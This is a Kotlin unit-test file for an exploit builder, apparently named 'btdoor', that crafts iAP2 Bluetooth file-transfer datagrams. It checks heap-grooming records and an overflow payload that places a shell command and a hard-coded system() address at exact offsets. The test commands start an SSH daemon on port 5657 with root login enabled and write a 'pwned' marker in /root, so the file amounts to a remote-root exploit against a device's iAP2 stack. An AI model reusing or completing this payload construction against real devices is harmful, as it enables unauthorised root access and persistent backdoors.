import com.toyobaru.btdoor.iap2.FtDatagram
import org.junit.Assert.assertArrayEquals
import org.junit.Assert.assertEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.fail
import org.junit.Test

class FtDatagramTest {
    @Test
    fun setupDatagramMatchesHarness() {
        // harness: setup_dg(E) = [0, 4] + E BE64, len 10
        val dg = FtDatagram.setup(0, 0x80)
        assertEquals(10, dg.size)
        assertEquals(0, dg[0].toInt())
        assertEquals(0x04, dg[1].toInt())
        for (i in 2 until 9) assertEquals(0, dg[i].toInt())
        assertEquals(0x80.toByte(), dg[9])
    }

    @Test
    fun startAndSuccessAreTwoBytes() {
        // iap2-rs send_start/send_success: [transfer_id][cmd]
        assertArrayEquals(byteArrayOf(0x03, 0x01), FtDatagram.start(3))
        assertArrayEquals(byteArrayOf(0x03, 0x05), FtDatagram.success(3))
    }

    @Test
    fun groomRecordMatchesHarness() {
        // harness: data_dg(0x80, b"\x41") len 3 → [tid, 0x80, 0x41]
        assertArrayEquals(byteArrayOf(0x00, 0x80.toByte(), 0x41), FtDatagram.groomRecord(0))
    }

    @Test
    fun firstDataTrap() {
        val dg = FtDatagram.firstData(1, 1)
        assertEquals(3, dg.size)
        assertEquals(0x01, dg[0].toInt())
        assertEquals(0x80.toByte(), dg[1])
        assertEquals(0x41.toByte(), dg[2])
    }

    @Test
    fun continuationAppendsTrailer() {
        // harness: data_dg(0x00, pay + b"\x43") len 0x82 con pay de 0x7F
        val pay = ByteArray(0x7F) { 0x43 }
        val dg = FtDatagram.continuation(0, pay)
        assertEquals(0x82, dg.size)
        assertEquals(0x00, dg[1].toInt())
        assertEquals(0x43.toByte(), dg[dg.size - 1])
    }

    @Test
    fun overflowPayloadLayoutExact() {
        val cmd = "/usr/sbin/sshd -p 5657 -o PermitRootLogin=yes".toByteArray() + byteArrayOf(0)
        assertEquals(46, cmd.size) // 45 + NUL ≤ 56
        val pay = FtDatagram.overflowPayload(cmd, 0x3890E3F500L)
        assertEquals(0x7F, pay.size)
        // header size record B = 0x71 LE64 en 0x17
        assertEquals(0x71, pay[0x17].toInt() and 0xFF)
        for (i in 1 until 8) assertEquals(0, pay[0x17 + i].toInt() and 0xFF)
        // comando en 0x1F
        assertArrayEquals(cmd, pay.copyOfRange(0x1F, 0x1F + cmd.size))
        // &system LE64 en 0x57
        val sys = 0x3890E3F500L
        for (i in 0 until 8) {
            assertEquals(((sys shr (8 * i)) and 0xFF).toInt(), pay[0x57 + i].toInt() and 0xFF)
        }
        // estado 5 LE32 en 0x77
        assertEquals(5, pay[0x77].toInt() and 0xFF)
        assertEquals(0, pay[0x78].toInt() and 0xFF)
        assertEquals(0, pay[0x79].toInt() and 0xFF)
        assertEquals(0, pay[0x7A].toInt() and 0xFF)
        // relleno 0x43 donde no hay campos
        assertEquals(0x43, pay[0x00].toInt() and 0xFF)
        assertEquals(0x43, pay[0x50].toInt() and 0xFF)
    }

    @Test
    fun commandValidation() {
        assertNull(FtDatagram.validateCommand("touch /root/pwned_iap2"))
        assertNull(FtDatagram.validateCommand("a".repeat(55))) // 55 + NUL = 56 OK
        assertNotNull(FtDatagram.validateCommand(""))
        assertNotNull(FtDatagram.validateCommand("a".repeat(56))) // 57 > 56
        assertNotNull(FtDatagram.validateCommand("ñ"))
    }

    @Test
    fun overflowRejectsLongCommand() {
        try {
            FtDatagram.overflowPayload(ByteArray(57), 0L)
            fail("debía rechazar comando > 56 con NUL")
        } catch (e: IllegalArgumentException) {
            // esperado
        }
    }
}
